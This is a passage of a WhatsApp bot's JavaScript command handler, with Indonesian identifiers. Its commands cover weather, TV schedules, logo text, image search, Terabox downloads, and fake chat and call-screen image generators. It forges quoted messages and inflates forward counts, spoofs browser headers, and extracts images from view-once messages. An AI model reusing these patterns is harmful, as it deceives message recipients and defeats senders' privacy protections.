            const kutipanPalsuPesanCuaca = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
            await sock.sendMessage(jid, {
              text: teksInformasiCuacaDaerah.trim(),
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              }
            }, { quoted: kutipanPalsuPesanCuaca })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorPencarianCuaca) {
          console.error(errorPencarianCuaca)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ JADWALTV / TV ] -----------------------\\

      case 'jadwaltv':
      case 'tv': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ɴᴀᴍᴀ ᴄʜᴀɴɴᴇʟ ᴛᴠ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴄᴇᴋ ᴊᴀᴅᴡᴀʟɴʏᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴊᴀᴅᴡᴀʟᴛᴠ ʀᴄᴛɪ`', msg)
        try {
          const saluranTelevisiPencarian = encodeURIComponent(text.trim())
          const responApiJadwalTelevisi = await axios.get(`https://api.cuki.biz.id/api/info/jadwaltv?apikey=${cukiApiKey}&channel=${saluranTelevisiPencarian}`)
          if (responApiJadwalTelevisi.data && responApiJadwalTelevisi.data.statusCode === 200 && responApiJadwalTelevisi.data.status) {
            const daftarJadwalAcaraTelevisi = responApiJadwalTelevisi.data.data || []
            if (daftarJadwalAcaraTelevisi.length === 0) return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ᴊᴀᴅᴡᴀʟ ᴀᴄᴀʀᴀ ʏᴀɴɢ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴜɴᴛᴜᴋ ᴄʜᴀɴɴᴇʟ ᴛᴇʀꜱᴇʙᴜᴛ.', msg)
            let teksInformasiJadwalTelevisi = `> 乂 *ᴊᴀᴅᴡᴀʟ ᴛᴠ\n\n`
            teksInformasiJadwalTelevisi += `╭─[ ✦ *ᴄʜᴀɴɴᴇʟ : ${text.trim().toUpperCase()}* ]\n`
            daftarJadwalAcaraTelevisi.forEach((daftarAcaraSaatIni) => {
              teksInformasiJadwalTelevisi += `│ ⬡ \`${daftarAcaraSaatIni.jam}\` : ${daftarAcaraSaatIni.acara}\n`
            })
            teksInformasiJadwalTelevisi += `╰─⬣`
            const kutipanPalsuPesanJadwalTelevisi = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
            await sock.sendMessage(jid, {
              text: teksInformasiJadwalTelevisi.trim(),
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              }
            }, { quoted: kutipanPalsuPesanJadwalTelevisi })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorPencarianJadwalTelevisi) {
          console.error(errorPencarianJadwalTelevisi)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

//---------------------[ FLAMING1 / FLAMING2 / FLAMING3 / FLAMING4 / FLAMING5 / FLAMING6 ] -----------------------\\

case 'flaming1':
    case 'flaming2':
    case 'flaming3':
    case 'flaming4':
    case 'flaming5':
    case 'flaming6': {
      await reactLoading()
      try {
        const targetCommand = typeof cmd !== 'undefined' ? cmd : (typeof command !== 'undefined' ? command : 'flaming1')
        const teksMasukanFlaming = text || (msg.message?.extendedTextMessage?.contextInfo?.quotedMessage?.conversation) || (msg.message?.extendedTextMessage?.contextInfo?.quotedMessage?.extendedTextMessage?.text)

        if (!teksMasukanFlaming) {
          await reactDone()
          return reply(sock, jid, `> ⬡ *ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ*\n\nᴄᴏɴᴛᴏʜ: .${targetCommand} ᴇʟɪɴɴ`, msg)
        }

        const peteFlamingScript = {
          flaming1: { script: 'fire-logo', referer: 'Design-Fire' },
          flaming2: { script: 'flame-logo', referer: 'Design-Flame' },
          flaming3: { script: 'flaming-logo', referer: 'Design-Flaming-Text-Animation' },
          flaming4: { script: 'flammen-logo', referer: 'Design-Flammen' },
          flaming5: { script: 'inferno-logo', referer: 'Design-Inferno' },
          flaming6: { script: 'lava-logo', referer: 'Design-Lava' }
        }

        const scriptFlamingDipilih = peteFlamingScript[targetCommand] || peteFlamingScript.flaming1

        const responJobFlaming = await axios.get('https://www.flamingtext.com/net-fu/image_output.cgi', {
          params: {
            script: scriptFlamingDipilih.script,
            text: teksMasukanFlaming.trim(),
            fontsize: 48,
            fontname: 'Agate',
            textColor: '#ff0000',
            textBorder: 20,
            justify: 2,
            imageWidth: 600,
            imageHeight: 300,
            useFixedSize: 'on'
          },
          headers: {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Referer': `https://www.flamingtext.com/logo/${scriptFlamingDipilih.referer}`,
            'Accept': '*/*'
          },
          timeout: 15000
        })

        const dataJobFlaming = responJobFlaming.data

        if (!dataJobFlaming || !dataJobFlaming.src) {
          throw new Error('Server FlamingText tidak mengembalikan src gambar')
        }

        const responGambarStream = await axios.get(dataJobFlaming.src, {
          headers: {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Accept': 'image/avif,image/webp,image/apng,image/svg+xml,image/*,*/*;q=0.8'
          },
          responseType: 'arraybuffer',
          timeout: 15000
        })

        const bufferGambarFlaming = Buffer.from(responGambarStream.data)

        let captionText = `> 乂 *ꜰʟᴀᴍɪꜱᴛ ɢᴛᴅᴛ*\n\n` +
                          `• *ᴛɪᴘᴇ:* *${targetCommand.toUpperCase()}*\n` +
                          `• *ᴛᴇxᴛ:* *${teksMasukanFlaming.trim().toUpperCase()}*\n\n` +
                          `> ⬡ ʙᴇʀɪᴋᴜᴛ ᴀᴅᴀʟᴀʜ ʜᴀꜱɪʟ ɢᴇɴᴇʀᴀᴛᴇ ꜰʟᴀᴍɪɴɢ ᴛᴇxᴛ ᴘɪʟɪʜᴀɴᴍᴜ.`

        const kutipanPalsuFlaming = {
          key: {
            fromMe: false,
            participant: '0@s.whatsapp.net',
            remoteJid: 'status@broadcast'
          },
          message: {
            conversation: '𝗘𝗟𝗜𝗡𝗡 𝗗𝗗𝗡 𝗦𝗟𝗦'
          }
        }

        await sock.sendMessage(jid, {
          image: bufferGambarFlaming,
          caption: captionText,
          contextInfo: {
            isForwarded: true,
            forwardingScore: 9999999,
            forwardedNewsletterMessageInfo: {
              newsletterJid: config.channelId,
              newsletterName: config.channelName,
              serverMessageId: 143
            }
          }
        }, { quoted: kutipanPalsuFlaming })

      } catch (errorProsesFlaming) {
        console.error(errorProsesFlaming)
        const targetSender = typeof sender !== 'undefined' ? sender : (msg.key.participant || msg.key.remoteJid)
        await sock.sendMessage(jid, {
          text: `> ❌ @${targetSender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴋᴇꜱᴀʟᴀʜᴀɴ ᴜᴘꜱᴛʀᴇᴀᴍ ꜱᴇʀᴠᴇʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`,
          mentions: [targetSender]
        }, { quoted: msg })
      }
      await reactDone()
      break
    }

      //---------------------[ IQC / IQC-CHAT ] -----------------------\\

      case 'iqc':
      case 'iqc-chat': {
        const quotedMsgIQC = msg.message?.extendedTextMessage?.contextInfo?.quotedMessage
        const quotedTextIQC = quotedMsgIQC ? (quotedMsgIQC.conversation || quotedMsgIQC.extendedTextMessage?.text || '') : ''
        const inputIQC = text || quotedTextIQC
        if (!inputIQC) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴛᴇᴋꜱ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴊᴀᴅɪᴋᴀɴ ɢᴀᴍʙᴀʀ ᴄʜᴀᴛ ɪǫᴄ.\n> ⬡ ᴄᴏɴᴛᴏʜ ᴀᴄᴀᴋ : `.ɪQᴄ ʜᴀʟᴏ ꜱᴇᴍᴜᴀ`\n> ⬡ ᴀᴛᴀᴜ ᴍᴀɴᴜᴀʟ : `.ɪQᴄ ʜᴀʟᴏ | 100 | 12.00 | TELKOMSEL`', msg)
        const parts = inputIQC.split('|').map(s => s.trim())
        const textIQC = parts[0]
        let batteryIQC = parts[1]
        let timeIQC = parts[2]
        let providerIQC = parts[3]
        if (!batteryIQC || !timeIQC || !providerIQC) {
          const providersList = ['INDOSAT', 'XL', 'TELKOMSEL', 'SMARTFREN', 'TRI', 'AXIS', 'LIVE.ON', 'BY.U']
          batteryIQC = Math.floor(Math.random() * 100) + 1
          timeIQC = `${String(Math.floor(Math.random() * 24)).padStart(2, '0')}.${String(Math.floor(Math.random() * 60)).padStart(2, '0')}`
          providerIQC = providersList[Math.floor(Math.random() * providersList.length)]
        }
        try {
          const apiUrl = `https://api.cuki.biz.id/api/maker/iqc-chat?apikey=${cukiApiKey}&text=${encodeURIComponent(textIQC)}&battery=${encodeURIComponent(batteryIQC)}&time=${encodeURIComponent(timeIQC)}&provider=${encodeURIComponent(providerIQC.toUpperCase())}`
          await sendImage(sock, jid, apiUrl, `> 乂 *ɪǫᴄ ᴄʜᴀᴛ\n> ʙᴀᴛᴇʀᴀɪ : \`${batteryIQC}%\`\n> ᴡᴀᴋᴛᴜ : \`${timeIQC}\`\n> ᴘʀᴏᴠɪᴅᴇʀ : \`${providerIQC.toUpperCase()}\``, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

//---------------------[ FAKECALL ] -----------------------\\

case 'fakecall': {
  const elynnBaileysModule = await import('elynn-baileys')
  const downloadContentFromMessage = elynnBaileysModule.downloadContentFromMessage
  const formDataModule = await import('form-data')
  const FormDataFakeCall = formDataModule.default || formDataModule
  const axiosModule = await import('axios')
  const axiosFakeCall = axiosModule.default || axiosModule

  let quotedFakeCall = null
  if (msg.message && msg.message.extendedTextMessage && msg.message.extendedTextMessage.contextInfo && msg.message.extendedTextMessage.contextInfo.quotedMessage) {
    quotedFakeCall = msg.message.extendedTextMessage.contextInfo.quotedMessage
  } else if (msg.message && msg.message.imageMessage && msg.message.imageMessage.contextInfo && msg.message.imageMessage.contextInfo.quotedMessage) {
    quotedFakeCall = msg.message.imageMessage.contextInfo.quotedMessage
  }

  let selfImgFakeCall = null
  if (msg.message && msg.message.imageMessage) {
    selfImgFakeCall = msg.message.imageMessage
  } else if (msg.message && msg.message.documentMessage && msg.message.documentMessage.mimetype && msg.message.documentMessage.mimetype.includes('image')) {
    selfImgFakeCall = msg.message.documentMessage
  }

  let imageUrlFakeCall = ''
  let nameFakeCall = ''
  let durationFakeCall = ''
  let imageBufferFakeCall = null
  let messageToDownloadFakeCall = null

  if (selfImgFakeCall) {
    messageToDownloadFakeCall = selfImgFakeCall
  } else if (quotedFakeCall) {
    if (quotedFakeCall.imageMessage) {
      messageToDownloadFakeCall = quotedFakeCall.imageMessage
    } else if (quotedFakeCall.documentMessage && quotedFakeCall.documentMessage.mimetype && quotedFakeCall.documentMessage.mimetype.includes('image')) {
      messageToDownloadFakeCall = quotedFakeCall.documentMessage
    } else if (quotedFakeCall.viewOnceMessage && quotedFakeCall.viewOnceMessage.message && quotedFakeCall.viewOnceMessage.message.imageMessage) {
      messageToDownloadFakeCall = quotedFakeCall.viewOnceMessage.message.imageMessage
    } else if (quotedFakeCall.viewOnceMessageV2 && quotedFakeCall.viewOnceMessageV2.message && quotedFakeCall.viewOnceMessageV2.message.imageMessage) {
      messageToDownloadFakeCall = quotedFakeCall.viewOnceMessageV2.message.imageMessage
    } else if (quotedFakeCall.viewOnceMessageV2Extension && quotedFakeCall.viewOnceMessageV2Extension.message && quotedFakeCall.viewOnceMessageV2Extension.message.imageMessage) {
      messageToDownloadFakeCall = quotedFakeCall.viewOnceMessageV2Extension.message.imageMessage
    }
  }

  if (messageToDownloadFakeCall) {
    try {
      const streamFakeCall = await downloadContentFromMessage(messageToDownloadFakeCall, 'image')
      let bufferArrayFakeCall = []
      for await (const chunk of streamFakeCall) {
        bufferArrayFakeCall.push(chunk)
      }
      imageBufferFakeCall = Buffer.concat(bufferArrayFakeCall)
    } catch (downloadError) {
      return reply(sock, jid, '> ⬣ ɢᴀɢᴀʟ ᴍᴇɴɢᴜɴᴅᴜʜ ᴍᴇᴅɪᴀ ᴅᴀʀɪ ᴡʜᴀᴛꜱᴀᴘᴘ. ᴘᴀꜱᴛɪᴋᴀɴ ɢᴀᴍʙᴀʀ ᴛɪᴅᴀᴋ ᴋᴀᴅᴀʟᴜᴡᴀʀꜱᴀ ᴀᴛᴀᴜ ʀᴜꜱᴀᴋ.', msg)
    }
  }

  if (imageBufferFakeCall) {
    try {
      const formUploadImgBBFakeCall = new FormDataFakeCall()
      const base64ImageStringFakeCall = imageBufferFakeCall.toString('base64')
      formUploadImgBBFakeCall.append('image', base64ImageStringFakeCall)

      const imgBBApiKeyStringFakeCall = String(config.imgBB?.apiKey || '')
      const imgBBUploadEndpointUrlFakeCall = `https://api.imgbb.com/1/upload?key=${imgBBApiKeyStringFakeCall}`

      const requestHeadersImgBBFakeCall = formUploadImgBBFakeCall.getHeaders()

      const uploadResponseImgBBFakeCall = await axiosFakeCall.post(imgBBUploadEndpointUrlFakeCall, formUploadImgBBFakeCall, {
        headers: requestHeadersImgBBFakeCall,
        timeout: 30000
      })

      if (uploadResponseImgBBFakeCall.data && uploadResponseImgBBFakeCall.data.success && uploadResponseImgBBFakeCall.data.data && uploadResponseImgBBFakeCall.data.data.url) {
        imageUrlFakeCall = uploadResponseImgBBFakeCall.data.data.url
      } else {
        return reply(sock, jid, '> ⬣ ɢᴀɢᴀʟ ᴍᴇɴɢᴜɴɢɢᴀʜ ɢᴀᴍʙᴀʀ ᴋᴇ ꜱᴇʀᴠᴇʀ ɪᴍɢʙʙ. ʀᴇꜱᴘᴏɴꜱ ᴀᴘɪ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ ᴀᴛᴀᴜ ɢᴀɢᴀʟ ᴅɪᴘʀᴏꜱᴇꜱ.', msg)
      }
    } catch (uploadErrorImgBB) {
      return reply(sock, jid, '> ⬣ ᴛᴇʀᴊᴀᴅɪ ᴋᴇꜱᴀʟᴀʜᴀɴ ᴋᴏɴᴇᴋꜱɪ ꜱᴀᴀᴛ ᴍᴇɴɢᴜɴɢɢᴀʜ ɢᴀᴍʙᴀʀ ᴋᴇ ꜱᴇʀᴠᴇʀ ɪᴍɢʙʙ. ᴘᴀꜱᴛɪᴋᴀɴ ᴀᴘɪ ᴋᴇʏ ᴠᴀʟɪᴅ ᴅᴀɴ ᴛɪᴅᴀᴋ ʟɪᴍɪᴛ.', msg)
    }

    const partsFakeCall = text ? text.split('|').map(stringPiece => stringPiece.trim()) : []
    nameFakeCall = partsFakeCall[0] && partsFakeCall[0] !== '' ? partsFakeCall[0] : 'Unknown'
    durationFakeCall = partsFakeCall[1] && partsFakeCall[1] !== '' ? partsFakeCall[1] : '00:08'

  } else {
    const partsFakeCall = text ? text.split('|').map(stringPiece => stringPiece.trim()) : []
    nameFakeCall = partsFakeCall[0] && partsFakeCall[0] !== '' ? partsFakeCall[0] : ''
    durationFakeCall = partsFakeCall[1] && partsFakeCall[1] !== '' ? partsFakeCall[1] : ''
    imageUrlFakeCall = partsFakeCall[2] && partsFakeCall[2] !== '' ? partsFakeCall[2] : ''
  }

  if (!nameFakeCall || !durationFakeCall || !imageUrlFakeCall) {
    const errorMessageWrongFormatFakeCall = '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ.\n> ⬡ ᴅᴇɴɢᴀɴ ʀᴇᴘʟʏ ꜰᴏᴛᴏ : `.ꜰᴀᴋᴇᴄᴀʟʟ ɴᴀᴍᴀ | 00:08`\n> ⬡ ᴅᴇɴɢᴀɴ ᴜʀʟ : `.ꜰᴀᴋᴇᴄᴀʟʟ ɴᴀᴍᴀ | 00:08 | ʜᴛᴛᴘꜱ://ʟɪɴᴋ.ᴄᴏᴍ/ꜰᴏᴛᴏ.ᴊᴘɢ`'
    return reply(sock, jid, errorMessageWrongFormatFakeCall, msg)
  }

  try {
    const encodedNameFakeCall = encodeURIComponent(nameFakeCall)
    const encodedDurationFakeCall = encodeURIComponent(durationFakeCall)
    const encodedAvatarFakeCall = encodeURIComponent(imageUrlFakeCall)

    const apiUrlFakeCall = `https://api.cuki.biz.id/api/canvas/fakecall?apikey=${cukiApiKey}&nama=${encodedNameFakeCall}&durasi=${encodedDurationFakeCall}&avatar=${encodedAvatarFakeCall}`

    const captionStringFakeCall = `> 乂 *ꜰᴀᴋᴇᴄᴀʟʟ\n> ɴᴀᴍᴀ : \`${nameFakeCall}\`\n> ᴅᴜʀᴀꜱɪ : \`${durationFakeCall}\``

    await sendImage(sock, jid, apiUrlFakeCall, captionStringFakeCall, msg)
  } catch (apiExecutionError) {
    logError(cmd, apiExecutionError, pushname, sender, jid, body)
    const _errTxt = `> ❌ @${sender.split('@')[0]} ɢᴀɢᴀʟ ɢᴇɴᴇʀᴀᴛᴇ ꜰᴀᴋᴇᴄᴀʟʟ ɪᴍᴀɢᴇ\n> ⬡ ${apiExecutionError?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
    await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
  }

  await reactDone()
  break
}

            //---------------------[ TERABOX ] -----------------------\\

            case 'terabox': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ʟɪɴᴋ ᴛᴇʀᴀʙᴏx ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴅᴏᴡɴʟᴏᴀᴅ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴛᴇʀᴀʙᴏx ʜᴛᴛᴘꜱ://ᴡᴡᴡ.ᴛᴇʀᴀʙᴏx.ᴄᴏᴍ/...`', msg)
        if (!text.startsWith('http')) return reply(sock, jid, '> ⬣ ʟɪɴᴋ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ, ᴘᴀꜱᴛɪᴋᴀɴ ᴍᴇɴɢɢᴜɴᴀᴋᴀɴ ʜᴛᴛᴘ ᴀᴛᴀᴜ ʜᴛᴛᴘꜱ.', msg)
        try {
          const responApiTerabox = await axios.get(`https://api.cuki.biz.id/api/downloader/terabox?apikey=${cukiApiKey}&url=${encodeURIComponent(text.trim())}`)
          if (responApiTerabox.data && responApiTerabox.data.statusCode === 200 && responApiTerabox.data.success) {
            const dataTerabox = responApiTerabox.data.results
            const fileTerabox = dataTerabox.files && dataTerabox.files.length > 0 ? dataTerabox.files[0] : null
            if (!fileTerabox) return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ꜰɪʟᴇ ʏᴀɴɢ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴅᴀʀɪ ʟɪɴᴋ ᴛᴇʀꜱᴇʙᴜᴛ.', msg)
            let teksInformasiTerabox = `> 乂 *𝗧𝗘𝗥𝗔𝗕𝗢𝗫\n\n`
            teksInformasiTerabox += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ꜰɪʟᴇ* ]\n`
            teksInformasiTerabox += `│ ⬡ ɴᴀᴍᴀ : \`${fileTerabox.name}\`\n`
            teksInformasiTerabox += `│ ⬡ ᴜᴋᴜʀᴀɴ : \`${fileTerabox.size}\`\n`
            teksInformasiTerabox += `╰─⬣\n\n`
            teksInformasiTerabox += `> ⬡ ꜱɪʟᴀᴋᴀɴ ɢᴜɴᴀᴋᴀɴ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ᴜɴᴛᴜᴋ ᴍᴇɴᴅᴏᴡɴʟᴏᴀᴅ ꜰɪʟᴇ ᴀᴛᴀᴜ ᴍᴇᴍʙᴜᴋᴀ ʟɪɴᴋɴʏᴀ.`
            const interaktifTerabox = {
              body: { text: teksInformasiTerabox.trim() },
              footer: { text: `✦ ᴛᴇʀᴀʙᴏx ᴅᴏᴡɴʟᴏᴀᴅᴇʀ sʏsᴛᴇᴍ` },
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              },
              nativeFlowMessage: {
                messageParamsJson: JSON.stringify({
                  limited_time_offer: {
                    text: `📥 ᴅᴏᴡɴʟᴏᴀᴅ ᴛᴇʀᴀʙᴏx ꜰɪʟᴇ`,
                    url: fileTerabox.downloadLink,
                    copy_code: `TERABOX-DOWNLOAD`,
                    expiration_time: Date.now() + 86400000
                  }
                }),
                buttons: [
                  {
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                      display_text: `📥 ᴅᴏᴡɴʟᴏᴀᴅ ꜰɪʟᴇ`,
                      url: fileTerabox.downloadLink,
                      merchant_url: fileTerabox.downloadLink
                    })
                  },
                  {
                    name: 'cta_copy',
                    buttonParamsJson: JSON.stringify({
                      display_text: `📋 ᴄᴏᴘʏ ʟɪɴᴋ ᴅᴏᴡɴʟᴏᴀᴅ`,
                      id: "copy_link_terabox",
                      copy_code: fileTerabox.downloadLink
                    })
                  }
                ]
              }
            }
            const pesanKirimTerabox = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: interaktifTerabox
                }
              }
            }, { quoted: msg, userJid: sock.user.jid })
            await sock.relayMessage(jid, pesanKirimTerabox.message, { messageId: pesanKirimTerabox.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorTerabox) {
          console.error(errorTerabox)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ BING / BINGIMG / IMAGE / IMG ] -----------------------\\

      case 'bing':
      case 'bingimg':
      case 'image':
      case 'img': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴘᴇɴᴄᴀʀɪᴀɴ ɢᴀᴍʙᴀʀ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴄᴀʀɪ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ʙɪɴɢ ᴋᴜᴄɪɴɢ`', msg)
        try {
          const responApiBing = await axios.get(`https://api.cuki.biz.id/api/search/bing?apikey=${cukiApiKey}&query=${encodeURIComponent(text.trim())}`)
          if (responApiBing.data && responApiBing.data.statusCode === 200 && responApiBing.data.status) {
            const dataHasilBing = responApiBing.data.data
            const daftarHasilBing = dataHasilBing.results || []
            if (daftarHasilBing.length === 0) return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ɢᴀᴍʙᴀʀ ʏᴀɴɢ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴜɴᴛᴜᴋ ǫᴜᴇʀʏ ᴛᴇʀꜱᴇʙᴜᴛ.', msg)

            const batasMaksimalBing = daftarHasilBing.length > 5 ? 5 : daftarHasilBing.length
            const albumBing = []

            for (let indeksBing = 0; indeksBing < batasMaksimalBing; indeksBing++) {
              const urlGambarBing = daftarHasilBing[indeksBing]
              albumBing.push({ image: { url: urlGambarBing } })
            }

            if (albumBing.length < 2) return reply(sock, jid, '> ⬣ ɢᴀᴍʙᴀʀ ʏᴀɴɢ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴋᴜʀᴀɴɢ ᴅᴀʀɪ 2, ᴛɪᴅᴀᴋ ʙɪꜱᴀ ᴅɪʙᴜᴀᴛ ᴀʟʙᴜᴍ.', msg)

            albumBing[0].caption = `> 乂 *𝗕𝗜𝗡𝗚\n> ⬡ ᴘᴇɴᴄᴀʀɪᴀɴ : \`${dataHasilBing.query}\`\n> ⬡ ᴛᴏᴛᴀʟ : \`${dataHasilBing.total}\`\n> ⬡ ᴅɪᴛᴀᴍᴘɪʟᴋᴀɴ : \`${albumBing.length}\`\n\n> ⬡ ʙᴇʀɪᴋᴜᴛ ᴀᴅᴀʟᴀʜ ʜᴀꜱɪʟ ᴘᴇɴᴄᴀʀɪᴀɴ ɢᴀᴍʙᴀʀ ᴅᴀʀɪ ʙɪɴɢ.`

            await sock.sendMessage(jid, {
              album: albumBing,
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              }
            }, { quoted: msg })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorBing) {
          console.error(errorBing)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

            //---------------------[ COMPRESSIMG ] -----------------------\\

            case 'compressimg': {
        const objekPesanCompress = Object.values(msg.message || {})
        const konteksInfoCompress = objekPesanCompress.map(nilaiPesan => nilaiPesan?.contextInfo).find(infoKonteks => infoKonteks?.quotedMessage) || {}
        const pesanTerkutipCompress = konteksInfoCompress?.quotedMessage || null
        let tautanGambarCompress = text.trim()
        if (pesanTerkutipCompress && (pesanTerkutipCompress.imageMessage || pesanTerkutipCompress.documentMessage?.mimetype?.includes('image'))) {
          const { downloadContentFromMessage } = await import('elynn-baileys')
          const aliranDataCompress = await downloadContentFromMessage(pesanTerkutipCompress.imageMessage || pesanTerkutipCompress.documentMessage, 'image')
          let bufferGambarCompress = Buffer.from([])
          for await (const potonganDataCompress of aliranDataCompress) {
            bufferGambarCompress = Buffer.concat([bufferGambarCompress, potonganDataCompress])
          }
          tautanGambarCompress = await uploadToImgBB(bufferGambarCompress)
        }
        if (!tautanGambarCompress) return reply(sock, jid, '> ⬣ ʟᴜ ʜᴀʀᴜꜱ ʀᴇᴘʟʏ ꜰᴏᴛᴏ ᴀᴛᴀᴜ ᴍᴀꜱᴜᴋɪɴ ʟɪɴᴋ ɢᴀᴍʙᴀʀɴʏᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴄᴏᴍᴘʀᴇꜱꜱɪᴍɢ ʜᴛᴛᴘꜱ://ʟɪɴᴋ.ᴄᴏᴍ/ꜰᴏᴛᴏ.ᴊᴘɢ`', msg)
        try {
          const responApiCompress = await axios.get(`https://api.cuki.biz.id/api/editing/compressimg?apikey=${cukiApiKey}&url=${encodeURIComponent(tautanGambarCompress)}`)
          if (responApiCompress.data && responApiCompress.data.statusCode === 200 && responApiCompress.data.success) {
            const dataHasilCompress = responApiCompress.data.data
            let teksInformasiCompress = `> 乂 *ᴄᴏᴍᴘʀᴇꜱꜱ ɪᴍᴀɢᴇ\n\n`
